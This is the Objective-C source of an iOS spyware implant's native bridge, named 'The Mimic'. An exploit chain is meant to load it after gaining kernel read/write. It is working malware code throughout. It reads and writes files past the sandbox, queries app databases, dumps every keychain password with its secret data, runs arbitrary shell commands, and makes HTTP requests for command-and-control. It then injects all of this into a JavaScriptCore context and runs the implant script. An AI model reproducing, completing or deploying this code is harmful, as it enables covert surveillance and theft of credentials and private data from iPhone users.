/**
 * The Mimic — iOS Native Bridge
 *
 * This Objective-C code creates the bridge between the JavaScript implant
 * (mimic_ios_implant.js) and iOS system APIs. It is loaded by the exploit
 * chain after achieving kernel R/W, and injects the bridge functions into
 * the JavaScriptCore context.
 *
 * The bridge provides:
 * - File system access (read/write/list/exists) bypassing sandbox
 * - SQLite database access (open/query/close)
 * - Keychain dump
 * - Shell execution
 * - HTTP requests (for C2 communication)
 * - Device information
 *
 * After the bridge is set up, the exploit chain loads mimic_ios_implant.js
 * which calls these functions via globalThis.__mimic_native_call etc.
 *
 * Compilation (within exploit chain context):
 *   clang -framework Foundation -framework Security -framework JavaScriptCore \
 *         -framework UIKit -lsqlite3 -o mimic_bridge mimic_native_bridge.m
 *
 * Or inject as dylib:
 *   clang -shared -framework Foundation ... -o mimic_bridge.dylib mimic_native_bridge.m
 */

#import <Foundation/Foundation.h>
#import <JavaScriptCore/JavaScriptCore.h>
#import <Security/Security.h>
#import <sqlite3.h>
#import <sys/utsname.h>
#import <sys/sysctl.h>
#import <sys/wait.h>
#import <spawn.h>
#import <dlfcn.h>

// ============================================================
// FILE SYSTEM ACCESS
// ============================================================

static NSDictionary* fs_read(NSDictionary *args) {
    NSString *path = args[@"path"];
    NSNumber *maxBytes = args[@"maxBytes"] ?: @(1048576);

    if (![[NSFileManager defaultManager] fileExistsAtPath:path]) {
        return @{@"error": @"not_found"};
    }

    NSFileHandle *fh = [NSFileHandle fileHandleForReadingAtPath:path];
    if (!fh) return @{@"error": @"permission_denied"};

    NSData *data = [fh readDataOfLength:[maxBytes unsignedIntegerValue]];
    [fh closeFile];

    // Try to return as string, fall back to base64
    NSString *str = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];
    if (str) {
        return @{@"data": str, @"size": @(data.length), @"encoding": @"utf8"};
    } else {
        return @{@"data": [data base64EncodedStringWithOptions:0],
                 @"size": @(data.length),
                 @"encoding": @"base64"};
    }
}

static NSDictionary* fs_write(NSDictionary *args) {
    NSString *path = args[@"path"];
    NSString *dataStr = args[@"data"];

    NSData *data;
    if ([dataStr hasPrefix:@"base64:"]) {
        data = [[NSData alloc] initWithBase64EncodedString:[dataStr substringFromIndex:7] options:0];
    } else {
        data = [dataStr dataUsingEncoding:NSUTF8StringEncoding];
    }

    BOOL ok = [data writeToFile:path atomically:YES];
    return @{@"success": @(ok)};
}

static NSDictionary* fs_list(NSDictionary *args) {
    NSString *path = args[@"path"];
    NSError *error;
    NSArray *contents = [[NSFileManager defaultManager]
                         contentsOfDirectoryAtPath:path error:&error];
    if (error) {
        return @{@"error": error.localizedDescription};
    }
    return @{@"files": contents ?: @[]};
}

static NSDictionary* fs_exists(NSDictionary *args) {
    NSString *path = args[@"path"];
    BOOL exists = [[NSFileManager defaultManager] fileExistsAtPath:path];
    return @{@"exists": @(exists)};
}

// ============================================================
// SQLITE ACCESS
// ============================================================

static NSMutableDictionary *g_sqlite_handles;

static NSDictionary* sqlite_open(NSDictionary *args) {
    NSString *path = args[@"path"];

    if (!g_sqlite_handles) {
        g_sqlite_handles = [NSMutableDictionary new];
    }

    sqlite3 *db;
    int rc = sqlite3_open_v2([path UTF8String], &db,
                              SQLITE_OPEN_READONLY | SQLITE_OPEN_NOMUTEX, NULL);
    if (rc != SQLITE_OK) {
        return @{@"error": [NSString stringWithUTF8String:sqlite3_errmsg(db)]};
    }

    NSString *handle = [NSString stringWithFormat:@"%p", db];
    g_sqlite_handles[handle] = [NSValue valueWithPointer:db];
    return @{@"handle": handle};
}

static NSDictionary* sqlite_query(NSDictionary *args) {
    NSString *handle = args[@"handle"];
    NSString *sql = args[@"sql"];

    NSValue *dbVal = g_sqlite_handles[handle];
    if (!dbVal) return @{@"error": @"invalid_handle"};

    sqlite3 *db = (sqlite3 *)[dbVal pointerValue];
    sqlite3_stmt *stmt;

    int rc = sqlite3_prepare_v2(db, [sql UTF8String], -1, &stmt, NULL);
    if (rc != SQLITE_OK) {
        return @{@"error": [NSString stringWithUTF8String:sqlite3_errmsg(db)]};
    }

    NSMutableArray *rows = [NSMutableArray new];
    int cols = sqlite3_column_count(stmt);

    while (sqlite3_step(stmt) == SQLITE_ROW) {
        NSMutableArray *row = [NSMutableArray new];
        for (int i = 0; i < cols; i++) {
            int type = sqlite3_column_type(stmt, i);
            switch (type) {
                case SQLITE_INTEGER:
                    [row addObject:@(sqlite3_column_int64(stmt, i))];
                    break;
                case SQLITE_FLOAT:
                    [row addObject:@(sqlite3_column_double(stmt, i))];
                    break;
                case SQLITE_TEXT: {
                    const char *text = (const char *)sqlite3_column_text(stmt, i);
                    [row addObject:text ? [NSString stringWithUTF8String:text] : [NSNull null]];
                    break;
                }
                case SQLITE_BLOB: {
                    const void *blob = sqlite3_column_blob(stmt, i);
                    int size = sqlite3_column_bytes(stmt, i);
                    NSData *data = [NSData dataWithBytes:blob length:size];
                    [row addObject:[data base64EncodedStringWithOptions:0]];
                    break;
                }
                default:
                    [row addObject:[NSNull null]];
                    break;
            }
        }
        [rows addObject:row];

        // Limit to 50000 rows to prevent memory issues
        if (rows.count >= 50000) break;
    }

    sqlite3_finalize(stmt);
    return @{@"rows": rows, @"columns": @(cols), @"count": @(rows.count)};
}

static NSDictionary* sqlite_close(NSDictionary *args) {
    NSString *handle = args[@"handle"];
    NSValue *dbVal = g_sqlite_handles[handle];
    if (dbVal) {
        sqlite3 *db = (sqlite3 *)[dbVal pointerValue];
        sqlite3_close(db);
        [g_sqlite_handles removeObjectForKey:handle];
    }
    return @{@"success": @YES};
}

// ============================================================
// KEYCHAIN DUMP
// ============================================================

static NSDictionary* keychain_dump(NSDictionary *args) {
    NSMutableArray *items = [NSMutableArray new];

    // Dump generic passwords (genp)
    NSDictionary *query = @{
        (__bridge id)kSecClass: (__bridge id)kSecClassGenericPassword,
        (__bridge id)kSecReturnAttributes: @YES,
        (__bridge id)kSecReturnData: @YES,
        (__bridge id)kSecMatchLimit: (__bridge id)kSecMatchLimitAll,
    };

    CFArrayRef results = NULL;
    OSStatus status = SecItemCopyMatching((__bridge CFDictionaryRef)query, (CFTypeRef *)&results);

    if (status == errSecSuccess && results) {
        for (NSDictionary *item in (__bridge NSArray *)results) {
            NSMutableDictionary *entry = [NSMutableDictionary new];
            entry[@"class"] = @"genp";

            if (item[(__bridge id)kSecAttrService])
                entry[@"service"] = item[(__bridge id)kSecAttrService];
            if (item[(__bridge id)kSecAttrAccount])
                entry[@"account"] = item[(__bridge id)kSecAttrAccount];
            if (item[(__bridge id)kSecAttrAccessGroup])
                entry[@"access_group"] = item[(__bridge id)kSecAttrAccessGroup];
            if (item[(__bridge id)kSecAttrAccessible])
                entry[@"accessible"] = item[(__bridge id)kSecAttrAccessible];

            NSData *data = item[(__bridge id)kSecValueData];
            if (data) {
                NSString *str = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];
                entry[@"data"] = str ?: [data base64EncodedStringWithOptions:0];
            }

            [items addObject:entry];
        }
        CFRelease(results);
    }

    // Dump internet passwords (inet)
    query = @{
        (__bridge id)kSecClass: (__bridge id)kSecClassInternetPassword,
        (__bridge id)kSecReturnAttributes: @YES,
        (__bridge id)kSecReturnData: @YES,
        (__bridge id)kSecMatchLimit: (__bridge id)kSecMatchLimitAll,
    };

    status = SecItemCopyMatching((__bridge CFDictionaryRef)query, (CFTypeRef *)&results);
    if (status == errSecSuccess && results) {
        for (NSDictionary *item in (__bridge NSArray *)results) {
            NSMutableDictionary *entry = [NSMutableDictionary new];
            entry[@"class"] = @"inet";

            if (item[(__bridge id)kSecAttrServer])
                entry[@"server"] = item[(__bridge id)kSecAttrServer];
            if (item[(__bridge id)kSecAttrAccount])
                entry[@"account"] = item[(__bridge id)kSecAttrAccount];
            if (item[(__bridge id)kSecAttrPort])
                entry[@"port"] = item[(__bridge id)kSecAttrPort];
            if (item[(__bridge id)kSecAttrProtocol])
                entry[@"protocol"] = item[(__bridge id)kSecAttrProtocol];

            NSData *data = item[(__bridge id)kSecValueData];
            if (data) {
                NSString *str = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];
                entry[@"data"] = str ?: [data base64EncodedStringWithOptions:0];
            }

            [items addObject:entry];
        }
        CFRelease(results);
    }

    return @{@"items": items, @"count": @(items.count)};
}

// ============================================================
// SHELL EXECUTION
// ============================================================

static NSDictionary* shell_exec(NSDictionary *args) {
    NSString *command = args[@"command"];

    // posix_spawn + pipe for iOS shell execution (no Foundation task API on iOS).
    int stdout_pipe[2], stderr_pipe[2];
    if (pipe(stdout_pipe) != 0 || pipe(stderr_pipe) != 0) {
        return @{@"error": @"pipe_failed"};
    }

    posix_spawn_file_actions_t actions;
    posix_spawn_file_actions_init(&actions);
    posix_spawn_file_actions_adddup2(&actions, stdout_pipe[1], STDOUT_FILENO);
    posix_spawn_file_actions_adddup2(&actions, stderr_pipe[1], STDERR_FILENO);
    posix_spawn_file_actions_addclose(&actions, stdout_pipe[0]);
    posix_spawn_file_actions_addclose(&actions, stderr_pipe[0]);

    const char *argv[] = {"/bin/sh", "-c", [command UTF8String], NULL};
    pid_t pid;
    int status = posix_spawn(&pid, "/bin/sh", &actions, NULL,
                              (char *const *)argv, NULL);
    posix_spawn_file_actions_destroy(&actions);

    close(stdout_pipe[1]);
    close(stderr_pipe[1]);

    if (status != 0) {
        close(stdout_pipe[0]);
        close(stderr_pipe[0]);
        return @{@"error": [NSString stringWithFormat:@"posix_spawn failed: %d", status]};
    }

    // Read stdout
    NSMutableData *outData = [NSMutableData data];
    char buf[4096];
    ssize_t n;
    while ((n = read(stdout_pipe[0], buf, sizeof(buf))) > 0) {
        [outData appendBytes:buf length:n];
    }
    close(stdout_pipe[0]);

    // Read stderr
    NSMutableData *errData = [NSMutableData data];
    while ((n = read(stderr_pipe[0], buf, sizeof(buf))) > 0) {
        [errData appendBytes:buf length:n];
    }
    close(stderr_pipe[0]);

    // Wait for child
    int exit_status;
    waitpid(pid, &exit_status, 0);

    NSString *output = [[NSString alloc] initWithData:outData encoding:NSUTF8StringEncoding] ?: @"";
    NSString *error = [[NSString alloc] initWithData:errData encoding:NSUTF8StringEncoding] ?: @"";

    return @{
        @"stdout": output,
        @"stderr": error,
        @"exit_code": @(WEXITSTATUS(exit_status)),
    };
}

// ============================================================
// HTTP REQUESTS
// ============================================================

static NSDictionary* http_request(NSDictionary *args) {
    NSString *urlStr = args[@"url"];
    NSString *method = args[@"method"] ?: @"GET";
    NSDictionary *headers = args[@"headers"];
    NSString *body = args[@"body"];

    NSURL *url = [NSURL URLWithString:urlStr];
    if (!url) return @{@"error": @"invalid_url"};

    NSMutableURLRequest *request = [NSMutableURLRequest requestWithURL:url];
    [request setHTTPMethod:method];
    [request setTimeoutInterval:15];

    if (headers) {
        for (NSString *key in headers) {
            [request setValue:headers[key] forHTTPHeaderField:key];
        }
    }

    if (body) {
        [request setHTTPBody:[body dataUsingEncoding:NSUTF8StringEncoding]];
    }

    __block NSDictionary *result = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);

    NSURLSessionDataTask *task = [[NSURLSession sharedSession]
        dataTaskWithRequest:request
        completionHandler:^(NSData *data, NSURLResponse *response, NSError *error) {
            if (error) {
                result = @{@"error": error.localizedDescription};
            } else {
                NSHTTPURLResponse *httpResp = (NSHTTPURLResponse *)response;
                NSString *bodyStr = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];

                NSMutableDictionary *r = [NSMutableDictionary new];
                r[@"status"] = @(httpResp.statusCode);
                r[@"body"] = bodyStr ?: [data base64EncodedStringWithOptions:0];

                // Try to parse as JSON
                @try {
                    id json = [NSJSONSerialization JSONObjectWithData:data options:0 error:nil];
                    if (json) r[@"json"] = json;
                } @catch (NSException *e) {}

                result = r;
            }
            dispatch_semaphore_signal(sem);
        }];

    [task resume];
    dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 15 * NSEC_PER_SEC));

    return result ?: @{@"error": @"timeout"};
}

// ============================================================
// DEVICE INFO
// ============================================================

static NSDictionary* device_info(NSDictionary *args) {
    struct utsname systemInfo;
    uname(&systemInfo);

    UIDevice *device = [UIDevice currentDevice];

    // Get CPU info
    size_t size;
    sysctlbyname("hw.machine", NULL, &size, NULL, 0);
    char *machine = malloc(size);
    sysctlbyname("hw.machine", machine, &size, NULL, 0);
    NSString *model = [NSString stringWithUTF8String:machine];
    free(machine);

    return @{
        @"name": device.name ?: @"",
        @"system_name": device.systemName ?: @"",
        @"system_version": device.systemVersion ?: @"",
        @"model": model ?: @"",
        @"sysname": [NSString stringWithUTF8String:systemInfo.sysname],
        @"nodename": [NSString stringWithUTF8String:systemInfo.nodename],
        @"release": [NSString stringWithUTF8String:systemInfo.release],
        @"version": [NSString stringWithUTF8String:systemInfo.version],
        @"machine": [NSString stringWithUTF8String:systemInfo.machine],
        @"identifier_vendor": device.identifierForVendor.UUIDString ?: @"",
    };
}

// ============================================================
// BRIDGE SETUP — Inject into JavaScriptCore context
// ============================================================

typedef NSDictionary* (*BridgeFunction)(NSDictionary *);

static NSDictionary* dispatch_native_call(NSString *function, NSDictionary *args) {
    static NSDictionary<NSString *, NSValue *> *handlers = nil;

    if (!handlers) {
        handlers = @{
            @"fs_read":       [NSValue valueWithPointer:(void *)fs_read],
            @"fs_write":      [NSValue valueWithPointer:(void *)fs_write],
            @"fs_list":       [NSValue valueWithPointer:(void *)fs_list],
            @"fs_exists":     [NSValue valueWithPointer:(void *)fs_exists],
            @"sqlite_open":   [NSValue valueWithPointer:(void *)sqlite_open],
            @"sqlite_query":  [NSValue valueWithPointer:(void *)sqlite_query],
            @"sqlite_close":  [NSValue valueWithPointer:(void *)sqlite_close],
            @"keychain_dump": [NSValue valueWithPointer:(void *)keychain_dump],
            @"device_info":   [NSValue valueWithPointer:(void *)device_info],
            @"http_request":  [NSValue valueWithPointer:(void *)http_request],
        };
    }

    NSValue *handlerVal = handlers[function];
    if (!handlerVal) return @{@"error": @"unknown_function"};

    BridgeFunction handler = (BridgeFunction)[handlerVal pointerValue];
    return handler(args ?: @{});
}

/**
 * Install the native bridge into a JSContext.
 * After this call, JavaScript code can use:
 *   globalThis.__mimic_native_call(functionName, argsDict)
 *   globalThis.__mimic_native_read(path, maxBytes)
 *   globalThis.__mimic_native_write(path, data)
 *   globalThis.__mimic_native_exec(command, timeout)
 */
void mimic_install_bridge(JSContext *ctx) {

    // Main dispatch function
    ctx[@"__mimic_native_call"] = ^NSDictionary *(NSString *func, NSDictionary *args) {
        return dispatch_native_call(func, args);
    };

    // Convenience: file read
    ctx[@"__mimic_native_read"] = ^NSDictionary *(NSString *path, NSNumber *maxBytes) {
        return fs_read(@{@"path": path, @"maxBytes": maxBytes ?: @(1048576)});
    };

    // Convenience: file write
    ctx[@"__mimic_native_write"] = ^NSDictionary *(NSString *path, NSString *data) {
        return fs_write(@{@"path": path, @"data": data});
    };

    // Convenience: shell exec
    ctx[@"__mimic_native_exec"] = ^NSDictionary *(NSString *command, NSNumber *timeout) {
        return shell_exec(@{@"command": command, @"timeout": timeout ?: @(30)});
    };

    // Load and execute the JS implant
    // In production: the exploit chain reads mimic_ios_implant.js from
    // its embedded payload or downloads it from the C2 server
}

/**
 * Entry point called by the exploit chain after kernel R/W is achieved.
 *
 * The exploit chain should:
 * 1. Obtain a JSContext (from WebKit process or create new)
 * 2. Call mimic_install_bridge(context)
 * 3. Load mimic_ios_implant.js into the context
 * 4. The implant auto-executes via its IIFE
 */
void mimic_bootstrap(JSContext *ctx, NSString *implantJS) {
    // Install native bridge
    mimic_install_bridge(ctx);

    // Execute implant
    [ctx evaluateScript:implantJS];
}
